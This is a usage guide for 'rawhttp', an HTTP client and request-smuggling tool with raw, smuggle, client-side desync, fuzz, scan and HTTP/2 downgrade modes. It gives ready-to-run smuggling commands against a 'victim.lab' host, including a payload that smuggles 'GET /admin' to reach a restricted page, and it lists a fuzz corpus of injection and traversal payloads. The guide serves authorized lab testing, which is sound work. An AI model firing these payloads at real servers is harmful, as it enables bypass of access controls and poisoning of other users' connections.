# rawhttp — Usage Guide

A complete, example-driven reference for every mode and flag.

> **Authorization.** Only send requests — especially smuggling/fuzzing
> payloads — at hosts you own or are explicitly authorized to test (your own
> lab, the [PortSwigger Web Security Academy](https://portswigger.net/web-security)).
> Unauthorized use is illegal.

---

## Contents

- [Install & build](#install--build)
- [The modes at a glance](#the-modes-at-a-glance)
- [Global options](#global-options-all-modes)
- [1. Normal client mode](#1-normal-client-mode)
- [2. Raw mode](#2-raw-mode)
- [3. Smuggle mode](#3-smuggle-mode)
- [4. CSD mode (client-side desync)](#4-csd-mode-client-side-desync)
- [5. Fuzz mode](#5-fuzz-mode)
- [6. Scan mode](#6-scan-mode)
- [7. HTTP/2 client & downgrade smuggling](#7-http2-client--downgrade-smuggling)
- [Interactive TUI (`rawhttp -T`)](#interactive-tui-rawhttp--t)
- [Output formats](#output-formats)
- [Timeouts](#timeouts)
- [Proxying (Burp / upstream)](#proxying-burp--upstream)
- [Exit codes & stdout/stderr contract](#exit-codes--stdoutstderr-contract)
- [Safety limits](#safety-limits)

---

## Install & build

Requires a C11 compiler and OpenSSL headers.

```sh
# Debian/Ubuntu: sudo apt-get install libssl-dev
# Arch:          already present via the base `openssl` package
make            # release build -> ./rawhttp (CLI + TUI)
make TUI=0      # CLI-only build, no ncurses dependency
make debug      # same, with AddressSanitizer + UBSan
make test       # build + run the unit suite (ASan/UBSan)
make clean
```

The interactive TUI (below) additionally needs ncurses headers
(`libncurses-dev` on Debian/Ubuntu, `ncurses` on Arch). It is enabled by
default; `make TUI=0` builds a CLI-only binary with no ncurses dependency.

Fuzzing (optional, needs clang for libFuzzer):

```sh
make fuzz          # build libFuzzer targets -> build/fuzz/
make fuzz-replay   # gcc + ASan: replay the seed corpus once (no clang needed)
```

---

## The modes at a glance

| Mode | Trigger | What it does |
|------|---------|--------------|
| **Normal** | a `URL` argument | Real HTTP/1.1 client: builds the request, frames the response (chunked / Content-Length / until-close), TLS with verification on. |
| **Raw** | `--raw FILE --target H:P` | Sends `FILE`'s bytes **verbatim**, zero normalization. Dumps whatever comes back. |
| **Smuggle** | `--smuggle TECH --target H:P` | Generates and sends a CL.TE / TE.CL / CL.CL / TE.TE / 0.CL / CL.0 desync payload. |
| **CSD** | `--csd --target H:P` | Client-side desync detector: poison + follow-up on one keep-alive connection, auto-compared against a clean baseline. Prints a **vulnerable / clean / inconclusive** verdict. |
| **Fuzz** | `--fuzz FILE --target H:P` | Replays a mutation corpus against a template, diffs each result vs a baseline. |
| **Scan** | `--scan-file FILE` | Fetches many URLs concurrently (pthreads), one result line each. |
| **HTTP/2** | `--h2 --target H:P` | HTTP/2 client (TLS+ALPN `h2`, or `--h2c` cleartext). Sends one request on stream 1, decodes the response; headers go on the wire verbatim. |
| **H2 smuggle** | `--h2smuggle TECH --target H:P` | HTTP/2 → HTTP/1.1 downgrade desync: `cl` / `te` / `crlf`. |

The modes are mutually exclusive. Every mode honors the [global options](#global-options-all-modes) below.

---

## Global options (all modes)

| Flag | Meaning |
|------|---------|
| `--timeout MS` | Connect **and** per read/write timeout in milliseconds. `0` (default) = no timeout. See [Timeouts](#timeouts). |
| `--proxy host:port` | Tunnel every connection through an HTTP `CONNECT` proxy. See [Proxying](#proxying-burp--upstream). |
| `--output raw\|pretty\|json` | Response rendering for **normal** and **scan** modes. Default `raw`. See [Output formats](#output-formats). |
| `--insecure` | Skip TLS certificate verification (chain **and** hostname). Opt-in, for lab targets with self-signed certs. |
| `--timing` | Print TTFB / total timing to stderr. |
| `-h`, `--help` | Full flag list. |

A slanted ASCII banner prints to **stderr** on startup when stderr is a
terminal (suppressed when redirected/piped; honors `NO_COLOR`). It never
touches stdout.

---

## 1. Normal client mode

```
rawhttp [-X METHOD] [-H 'K: V'] [-d DATA | --data-file FILE] [options] URL
```

A standards-aware HTTP/1.1 client. Parses the URL, connects (TLS for
`https://`), builds the request, and frames the response body using the same
precedence a real client does: **chunked → Content-Length → read-until-close**.

### Options

| Flag | Meaning |
|------|---------|
| `-X, --method METHOD` | HTTP method. Default `GET`, or `POST` when a body is given. |
| `-H 'Name: Value'` | Add a request header. Repeatable. Sent **verbatim, in order**. |
| `-d, --data DATA` | Request body from a literal string. |
| `--data-file FILE` | Request body read verbatim from a file (binary-safe). |

### Auto-added headers

Unless you supply your own (case-insensitive match), rawhttp adds:

- `Host:` — from the URL authority (with a non-default port when relevant).
- `Connection: close`
- `User-Agent: rawhttp/0.1`
- `Content-Length:` — only when there is a body.

Supplying any of these via `-H` suppresses the auto version — that is the
control surface the smuggling/desync work relies on.

### Examples

```sh
# Simplest GET
rawhttp http://example.com/

# HTTPS with timing
rawhttp --timing https://example.com/

# Custom method + headers + JSON body
rawhttp -X POST \
        -H 'Content-Type: application/json' \
        -H 'Authorization: Bearer TOKEN' \
        -d '{"hello":"world"}' \
        https://api.example.com/v1/things

# Body from a file, machine-readable output
rawhttp --data-file ./payload.bin --output json https://example.com/upload

# Talk to a self-signed lab host
rawhttp --insecure https://localhost:8443/
```

---

## 2. Raw mode

```
rawhttp --raw FILE --target host:port [--raw2 FILE] [--crlf] [--tls] [options]
```

Sends the exact bytes of `FILE` on the wire — **no** request building, **no**
header normalization, **no** response parsing. It connects, writes the bytes,
then reads until the peer closes or goes idle (`RH_RAW_IDLE_TIMEOUT_MS`, 2s),
and dumps everything received. This is what makes hand-crafted, deliberately
malformed requests possible.

| Flag | Meaning |
|------|---------|
| `--raw FILE` | The payload file. |
| `--raw2 FILE` | Optional second payload, sent **immediately after** the first on the **same connection** (real pipelining). |
| `--target host:port` | Where to connect (required — raw mode has no URL/scheme). |
| `--crlf` | Convert every lone `\n` (not already `\r\n`) to `\r\n` before sending, so you can author payloads in a normal editor. Existing `\r\n` is left untouched. |
| `--tls` | Wrap the connection in TLS. |

rawhttp prints a hex+ASCII dump of exactly what it sends before sending, so
you can trust the bytes.

### Example

```sh
printf 'GET / HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n' > req.txt
rawhttp --raw req.txt --target victim.lab:80
```

---

## 3. Smuggle mode

```
rawhttp --smuggle cl.te|te.cl|cl.cl|te.te|0.cl|cl.0 --target host:port [options]
```

Generates a request-smuggling payload and sends it like raw mode. See
[SMUGGLING.md](SMUGGLING.md) for the theory and payload anatomy.

| Flag | Meaning | Default |
|------|---------|---------|
| `--smuggle TECH` | `cl.te`, `te.cl`, `cl.cl`, `te.te`, `0.cl`, or `cl.0` (case-insensitive). | — |
| `--target host:port` | Where to connect. | — |
| `--path PATH` | Request path. | `/` |
| `--smuggle-host H` | `Host` header value. | the `--target` host |
| `--smuggled BYTES` | The bytes left dangling for the desynced back-end. | `SMUGGLED` |
| `--cl1 N` | Override the first `Content-Length`. | technique default |
| `--cl2 N` | Override CL.CL's second `Content-Length`. | technique default |
| `--te-obfs NAME` | TE.TE only: which TE-header obfuscation to send — `dupe`, `space-colon`, `tab`, `leading-space`, `vert-tab`, `bad-value`, `nl`, or `cr`. | `dupe` |
| `--probe` | After the payload, send a plain follow-up `GET /rawhttp-probe` on the **same connection**. A wrong-looking response to the probe is what actually confirms a desync. | off |
| `--probe-path PATH` | Path for the follow-up GET (implies `--probe`). Default `/rawhttp-probe`. For **CL.0 / 0.CL** set it to a real path like `/`: the smuggled request's response is delivered to this follow-up, so you read it directly (e.g. smuggle `GET /admin`, probe `/`, read the admin page). | `/rawhttp-probe` |

### Examples

```sh
# Generate + send a CL.TE payload, then confirm with a probe
rawhttp --smuggle cl.te --target victim.lab:80 --probe --timing

# TE.CL against a specific vhost/path
rawhttp --smuggle te.cl --target victim.lab:80 \
        --smuggle-host app.internal --path /admin

# CL.CL with a deliberate header disagreement
rawhttp --smuggle cl.cl --target victim.lab:80 --cl1 6 --cl2 0

# TE.TE: try each TE-header obfuscation until a front/back pair disagrees
rawhttp --smuggle te.te --target victim.lab:80 --te-obfs space-colon --probe
rawhttp --smuggle te.te --target victim.lab:80 --te-obfs tab --probe

# 0.CL: front-end sees no body, back-end reads Content-Length. A --cl1 larger
# than the body makes a vulnerable back-end hang waiting for bytes that never come.
rawhttp --smuggle 0.cl --target victim.lab:80 --cl1 100 --timing

# CL.0: front-end forwards the body, back-end ignores Content-Length and runs
# the body as a standalone request. --smuggled is that full request.
rawhttp --smuggle cl.0 --target victim.lab:80 \
        --smuggled $'GET /admin HTTP/1.1\r\nHost: app.internal\r\n\r\n' --probe
```

The default payloads match PortSwigger's reference bytes; see
[`examples/`](../examples/).

---

## 4. CSD mode (client-side desync)

```
rawhttp --csd --target host:port [--path P] [--smuggled BYTES] [--cl1 N] [--probe-path P] [--timing]
```

A **client-side desync** (James Kettle, *Browser-Powered Desync Attacks*) needs no
front-end/back-end chain. It targets **one** server that (a) ignores the body on some
endpoint — a redirect, a static file, a 404, any handler that answers before reading the
body — yet (b) does **not** close the connection afterwards. The ignored body stays buffered
on the socket and prefixes whatever request comes next on that same keep-alive connection —
which, in the real attack, is a request a victim's browser makes.

Unlike `--smuggle` (which dumps bytes for you to read), `--csd` runs the confirmation
automatically and prints a verdict:

1. **baseline** — send a plain follow-up `GET` **alone** on a clean connection;
2. **poisoned** — send the keep-alive poison `POST` + the same follow-up back-to-back on
   **one** connection.

If the follow-up's response changed (different status) or vanished (fewer responses than the
clean `baseline + 1`), the body leaked onto the connection → **vulnerable**.

| Flag | Meaning | Default |
|------|---------|---------|
| `--csd` | Run the detector. | — |
| `--target host:port` | Where to connect. | — |
| `--path PATH` | Endpoint to poison — one that ignores the body yet keeps the connection open. | `/` |
| `--smuggle-host H` | `Host` header value. | the `--target` host |
| `--smuggled BYTES` | Body left to prefix the next request. An inert marker is enough to detect the leak (it corrupts the follow-up into an error); pass a full request for a working PoC. | `SMUGGLED` |
| `--cl1 N` | Override the `Content-Length`, verbatim. `N` **larger** than the body makes the backend hang waiting for bytes that never arrive — the timing tell; pair with `--timing`. | body length |
| `--probe-path PATH` | Path for the follow-up `GET` whose response is compared. Use a path that normally answers. | `/` |
| `--pause MS` | **Pause-based CL.0.** Split the poison, send part 1, wait `MS` for an early response, then send the rest. A server that answers the **head** before the body is the pause-based tell. | off |
| `--pause-at N` | Split at byte offset `N` instead of after the head. Needs `--pause`. | after head |
| `--timing` | Also print baseline-vs-poisoned TTFB/total. | off |

Exit status is always `0` on a completed run; the verdict (on stderr) carries the finding.

```bash
# Detect CSD on a redirect endpoint
rawhttp --csd --target victim.lab:80 --path /redirect

# Probe for a backend hang with an oversized Content-Length
rawhttp --csd --target victim.lab:80 --path /redirect --cl1 100 --timing

# Working PoC: smuggle a complete request as the leaked body
rawhttp --csd --target victim.lab:80 --path /redirect \
        --smuggled $'GET /404 HTTP/1.1\r\nX-Ignore: x' --probe-path /

# Pause-based CL.0: some servers only desync when you pause after the head
rawhttp --csd --target victim.lab:80 --path /redirect --pause 500

# Pause mid-body instead of after the head
rawhttp --csd --target victim.lab:80 --path /redirect --pause 500 --pause-at 40
```

**Pause-based detection.** When `--pause MS` is set the run reports a third line,
`during pause: N response(s)`. Any response seen during the pause means the server
answered the request head before the body arrived — a definitive pause-based CL.0.
If the pause stays silent, the verdict falls back to the normal baseline-vs-follow-up
comparison, so a plain CL.0 is still caught.

---

## 5. Fuzz mode

```
rawhttp --fuzz FILE --target host:port [--marker STR] [--crlf] [--tls] [options]
```

Marker-based mutation fuzzing. Takes a raw request template containing a
marker (default `FUZZ`), substitutes each corpus payload in turn, sends it,
and diffs the result against a **baseline** (the template with the marker
replaced by a neutral value).

| Flag | Meaning | Default |
|------|---------|---------|
| `--fuzz FILE` | Request template containing the marker. | — |
| `--target host:port` | Where to connect. | — |
| `--marker STR` | The text in `FILE` to replace each iteration. | `FUZZ` |

### Built-in corpus (12 payloads)

Empty, long-1000-`A`, long-10000-`A`, CRLF-injection, NUL byte, control
chars, path traversal, format string, SQL quote, overlong-UTF-8 NUL, negative
number, huge number.

### Anomaly flags

Each mutation is compared to the baseline on three axes; the raw numbers print
regardless, the flags just draw your eye:

- **`[status]`** — HTTP status code differs.
- **`[length]`** — response length differs by more than `max(10%, 50 bytes)`.
- **`[timing]`** — TTFB exceeds `3× baseline + 200 ms`.
- **`[send-failed]`** — the request itself errored (connection/timeout).

### Example

```sh
printf 'GET /search?q=FUZZ HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n' > tmpl.txt
rawhttp --fuzz tmpl.txt --target victim.lab:80 --marker FUZZ
```

---

## 6. Scan mode

```
rawhttp --scan-file FILE [--concurrency N] [options]
```

Fetches many URLs concurrently via a pthread worker pool, printing one result
line per target **in input order**.

| Flag | Meaning | Default |
|------|---------|---------|
| `--scan-file FILE` | File of URLs, one per line. Blank lines and `#` comments are skipped. | — |
| `--concurrency N` | Number of worker threads. Clamped to `[1, target count]`. | `1` |

Each target is a full normal-mode `GET` (so it honors `--timeout`, `--proxy`,
`--insecure`). `--output json` emits a JSON array instead of the table.

### Example

```sh
cat > targets.txt <<'EOF'
# internal hosts
http://web1.lab/
http://web2.lab/health
https://web3.lab/
EOF

rawhttp --scan-file targets.txt --concurrency 8 --timeout 3000
rawhttp --scan-file targets.txt --concurrency 8 --output json > results.json
```

Table columns: `URL  STATUS  LEN  TTFB(ms)  TOTAL(ms)`; failed targets show
`-` and the error in parentheses.

---

## 7. HTTP/2 client & downgrade smuggling

HTTP/2 is framed and length-prefixed, so a CL/TE confusion cannot live *inside*
an H2 connection. The desync appears at the seam where an HTTP/2 front-end
**rewrites** a request into HTTP/1.1 for its back-end: whatever the front-end
copies across — a `content-length` you supplied, a `transfer-encoding` it
should have stripped, a CR/LF sitting in a header value — can reframe the
HTTP/1.1 request the back-end reads. rawhttp hand-rolls just enough HTTP/2
(connection preface, SETTINGS, HPACK, HEADERS/DATA on stream 1) to send a
request **without validating it**, which is exactly what a conforming stack
will not do for you.

### General H2 client

```sh
# Plain GET over TLS (ALPN negotiates "h2")
rawhttp --h2 --target example.com:443 --path /

# Custom method, headers and body; --smuggle-host sets :authority
rawhttp --h2 --target example.com:443 --path /api -X POST \
        -H 'content-type: application/json' -d '{"x":1}'

# Cleartext h2c prior-knowledge (no TLS, no upgrade dance)
rawhttp --h2c --h2 --target 127.0.0.1:8080 --path /
```

Headers from `-H` are HPACK-encoded as literal fields with literal (never
Huffman) names, verbatim — uppercase names, duplicate headers and embedded
control bytes all reach the wire unchanged. The response is HPACK-decoded
(static + dynamic table, Huffman) and printed as `:status`, the header lines,
then the body; a per-frame trace goes to stderr.

> If the server does not select `h2` in ALPN, rawhttp warns and sends the H2
> preface anyway (the peer will usually `GOAWAY`). For a known cleartext h2c
> endpoint use `--h2c`.

### Downgrade smuggling (`--h2smuggle`)

| TECH | Injected | Downgrade effect |
|------|----------|------------------|
| `cl` | `content-length: <len-1>` + a DATA body | Back-end reads fewer body bytes than sent; the remainder starts the next request. |
| `te` | `transfer-encoding: chunked` + a chunked body | Illegal in H2, but a lax front-end forwards it; the back-end switches to chunked framing. |
| `crlf` | a header value containing `\r\n<smuggled>` | A naive `name: value\r\n` rewrite splits the value onto its own HTTP/1.1 line. |

```sh
# H2.CL: smuggle a request prefix past a short content-length
rawhttp --h2smuggle cl --target victim.lab:443 --path / \
        --smuggled $'GET /admin HTTP/1.1\r\nX-Ignore: x'

# H2.TE: front-end keeps H2 framing, back-end honors chunked
rawhttp --h2smuggle te --target victim.lab:443 --smuggled 'SMUGGLED'

# H2.CRLF: split the request via a CR/LF in a header value
rawhttp --h2smuggle crlf --target victim.lab:443 \
        --smuggled $'GET /admin HTTP/1.1\r\nHost: victim.lab'

# cl advertises body_len-1 by default; override it explicitly
rawhttp --h2smuggle cl --cl1 0 --target victim.lab:443 --smuggled 'X'
```

`--path` sets `:path`, `--smuggle-host` sets `:authority`, `--smuggled` is the
dangling payload (default `SMUGGLED`). Method defaults to `POST` for `cl`/`te`
(they carry a body) and `GET` for `crlf`. Confirmation is behavioral: watch the
frame trace and the back-end's response — a `400`, a `RST_STREAM`/`GOAWAY`, or a
hang (pair with `--timeout` and `--timing`) are the tells that the downgraded
request reframed.

See [docs/SMUGGLING.md](SMUGGLING.md#http2-downgrade-desync) for the theory.

---

## Interactive TUI (`rawhttp -T`)

For interactive use, launch the ncurses front-end:

```sh
./rawhttp -T          # or --tui
```

It is an **additional interface over the same engine**, not a second client:
it collects your input, configures the chosen mode, calls the exact same
library functions the CLI uses, and shows the result. Raw request bytes are
never modified for display — what you see sent is what goes on the wire.

The TUI refuses to start unless stdin and stdout are an interactive terminal
(so pipes and redirects fall back to the CLI), and it reports when the
terminal is too small (minimum 40×10). The terminal is always restored on
exit, including on `Ctrl+C`.

### Flow

1. **Main menu** — choose an operating mode (Normal, Raw, Smuggle, Fuzz, Scan,
   HTTP/2 Client, HTTP/2 Smuggling).
2. **Configuration** — a form exposing only the options that mode supports,
   pre-filled with the same defaults as the CLI. Required fields are validated
   before execution.
3. **Results** — Normal/Raw/Smuggle/HTTP-2 show two scrollable windows
   (**REQUEST** | **RESPONSE**); Fuzz/Scan show a single scrollable results
   log. Press `Esc` to return to the configuration form and run again. The H2
   modes show the decoded request intent on the left and the frame trace plus
   decoded `:status`/headers/body on the right (edit-and-resend is Normal-only,
   since it replays HTTP/1.1 bytes).

### Tabs

The bar at the top of the screen lists the open tabs. Each tab is fully
independent — its own mode, options, timeout/proxy, request, response and
editor state — and requests in different tabs run at the same time. A `*`
after a tab's name means its request is still running.

| Key | Command | Action |
| --- | ------- | ------ |
| `gn` | `:tabnew [NAME]` | open a new tab after the current one |
| `gx` | `:tabclose`, `:q` | close the current tab (`:q` on the last tab quits) |
| `gr` | `:tabrename [NAME]` | rename the current tab; an empty name restores the automatic one |
| `gt` | `:tabnext` | next tab (wraps around) |
| `gT` | `:tabprevious` | previous tab (wraps around) |
| `3gt` | `:tabnext 3` | go to tab 3 |
| | `:qa` | quit without asking |

These work on every screen in NAV mode, including the REQUEST editor; while
typing in INSERT mode they are plain text, so press `Esc` first. At a prompt,
`Enter` accepts, `Esc` cancels and `Ctrl+u` clears the line. Vim's short forms
`:tabe`, `:tabc`, `:tabn` and `:tabp` work too.

Closing a tab discards its request and response. If the request is still in
flight it is not aborted: it finishes in the background and its result is
dropped. Up to 64 tabs can be open. Tabs are not saved when you quit.

### Edit & resend the request (Repeater)

In **Normal** and both **HTTP/2** modes, after a request runs you can edit it
in place and resend without leaving the results screen — a lightweight
Repeater:

- Focus the **REQUEST** window and press `i` to start editing its raw bytes.
- Vim-style editing: `i`/`a` insert/append, `Esc` returns to NAV, `h`/`j`/`k`/`l`
  move, `0`/`$` line start/end, `gg`/`G` top/bottom, `x` deletes a byte.
- In NAV, press `Enter` to **resend the edited request** to the same
  host/port/TLS; the RESPONSE window and status refresh in place.
- For **HTTP/1.1** the bytes are resent verbatim — exactly what you typed goes
  on the wire, nothing is re-normalized.
- For **HTTP/2** the REQUEST pane is an editable text form: one `name: value`
  per line (pseudo-headers keep their leading `:`), a blank line, then the body.
  Header values are shown C-escaped (`\r` `\n` `\t` `\xNN`) so an injected
  CR/LF stays on one line and is sent exactly; the body after the blank line is
  verbatim. On `Enter` it is re-encoded (HPACK) and sent on a fresh stream.

Editing applies to the request/response layout (Normal and HTTP/2) only; Raw
and Smuggle show a hex dump of the payload and Fuzz/Scan show a results log, so
their panes are not edited here — Smuggle has its own composer instead (below).

### Smuggled-payload composer (Smuggle & HTTP/2 Smuggling)

In the Smuggle and HTTP/2 Smuggling config forms the **Smuggled payload** field
opens a full-screen composer (press `Enter` on it). Instead of a single line of
bytes you get a multi-line editor for the smuggled request, so you can see and
write exactly what is being smuggled:

- **Left pane** — the payload you are smuggling, edited as multi-line text.
  Each line is joined with `CRLF` when the request is built, so you type a
  normal-looking request (`GET /admin HTTP/1.1`, `Host: ...`, ...).
- **Right pane** — a live, byte-accurate preview of the *whole* assembled
  request (readable text, CRLF shown as line breaks, other control bytes as
  `\xNN`). It updates as you type and recomputes `Content-Length` etc.
- **Locked** — the technique, target, host and path are shown at the top but
  not editable here; they come from the config page, so only the smuggled part
  is in your hands.
- `Tab` switches focus between the two panes (use it to scroll a long preview
  with `j`/`k`), `Esc` saves back to the field and returns to the config form.

The composer only edits the payload; press **[ Execute ]** on the config form
to actually build and send it, exactly as before.

### Key map

A simple two-mode (Vim-like) model: **NAV** for navigation, **INSERT** for
text entry. The current mode is shown in the status bar.

| Key | Action |
| --- | ------ |
| `j` / `↓` | move / scroll down |
| `k` / `↑` | move / scroll up |
| `h` / `l` | move left / right (pan long lines; cursor in INSERT) |
| `gg` | jump to beginning |
| `G` | jump to end |
| `Ctrl+w w` | switch between the REQUEST and RESPONSE windows |
| `Enter` | select / cycle a choice / **Execute** |
| `i` | enter INSERT mode on a text field |
| `Esc` | leave INSERT, or go back a screen |
| `Tab` | inserts a literal tab in INSERT (**never** switches windows) |
| `?` | contextual help |
| `gt` / `gT` / `gn` / `gx` / `gr` | tabs: next / previous / new / close / rename (see [Tabs](#tabs)) |
| `:` | command line |
| `q` | quit (asks first when several tabs are open) |

**Window switching is a real two-key sequence**, exactly like Vim: press
`Ctrl+w`, release it, then press `w`. `Ctrl+w` on its own does nothing until
the next key; if that key is not `w` it is handled normally and nothing is
lost. In INSERT mode text entry always wins — `j`, `k`, `h`, `l`, `Tab`, and
`Ctrl+w` are all literal input there, so editing a URL or header is never
hijacked by a navigation shortcut.

### Editing a field

Move to a field with `j`/`k`. For text/file/number fields press `i` (or
`Enter`) to edit, type, and `Esc` to confirm. For choice fields (e.g. output
format, smuggle technique) and toggles (e.g. TLS, Insecure), `Enter` or
`h`/`l` cycle the value. Move to the **[ Execute ]** row and press `Enter` to
run; validation errors appear in the status bar.

### Notes & limits

- Execution runs on one worker thread per tab, so the UI never freezes during a
  request; a spinner shows while it works. A tab runs one request at a time:
  if you press `Esc` while it is running, wait for it to finish before you
  execute again in that tab.
- Very large responses are rendered up to an 8&nbsp;MiB view window (panes show
  a "truncated" marker past that); the full bytes are kept intact in memory and
  are never altered.
- On quit while a request is still in flight, the terminal is restored first,
  then the tool waits for the in-flight network operation to finish (bounded by
  `--timeout`/the field's timeout if set). Press `Ctrl+C` to abort the wait.

---

## Output formats

`--output` controls normal- and scan-mode rendering.

- **`raw`** (default) — status line, headers, blank line, then the body
  written **byte-exactly** via `write()` (binary-safe; embedded NULs pass
  through).
- **`pretty`** — the same, with human separators (`--- HTTP/1.1 200 OK (N
  headers) ---`, `--- body (N bytes) ---`).
- **`json`** — one JSON object: `status`, `http_version`, `reason`,
  `headers[]`, and `body_base64` (the body is base64-encoded so binary bodies
  are lossless). Header/reason strings are JSON-escaped.

```sh
rawhttp --output json https://example.com/ | jq .status
```

---

## Timeouts

`--timeout MS` bounds three things with one value:

- **Connect** — via a non-blocking `connect()` + `poll()`. A hung SYN fails
  fast instead of blocking on the OS default (~2 min).
- **Each read** and **each write** — via `SO_RCVTIMEO` / `SO_SNDTIMEO`, which
  also bounds TLS I/O (it sits on the same fd).

A timeout surfaces as the error `operation timed out`. `0` disables all three
(classic blocking behavior).

```sh
rawhttp --timeout 2000 https://slow.example.com/   # give up after 2s
```

---

## Proxying (Burp / upstream)

`--proxy host:port` routes **every** connection (all modes) through an HTTP
`CONNECT` tunnel — point it at Burp to inspect exactly what rawhttp sends.

Because it tunnels the real `host:port`, TLS still terminates **end-to-end at
the target**, so certificate verification is unaffected.

```sh
rawhttp --proxy 127.0.0.1:8080 https://example.com/
rawhttp --proxy 127.0.0.1:8080 --smuggle cl.te --target victim.lab:80 --probe
```

A non-2xx `CONNECT` reply surfaces as `Connection failed`.

---

## Exit codes & stdout/stderr contract

- **Exit `0`** on success, **`1`** on any error (bad args, DNS/connect/TLS
  failure, parse error, timeout, limit exceeded).
- **stdout** carries only the payload you asked for — the response body/dump
  (raw/pretty), the JSON document, or the scan table. Safe to pipe.
- **stderr** carries everything else: the banner, `--timing` lines, progress
  (`--- sending N bytes ---`), logs, and errors.

```sh
rawhttp --output json https://example.com/ 2>/dev/null | jq .   # clean JSON
```

Log verbosity is compiled to warn-level by default; internal `LOG_*` macros
gate on a global level (wired for future `-v` flags).

---

## Safety limits

Hardening bounds that make malformed/hostile responses fail cleanly instead of
exhausting memory (all surface as `exceeded configured safety limit`):

| Limit | Value |
|-------|-------|
| Header block | 64 KiB |
| Chunk-size line | 1 KiB |
| Single chunk | 64 MiB |
| Total body | 512 MiB |

These apply to response parsing; raw-mode *sending* is never bounded — you
send exactly what you wrote.
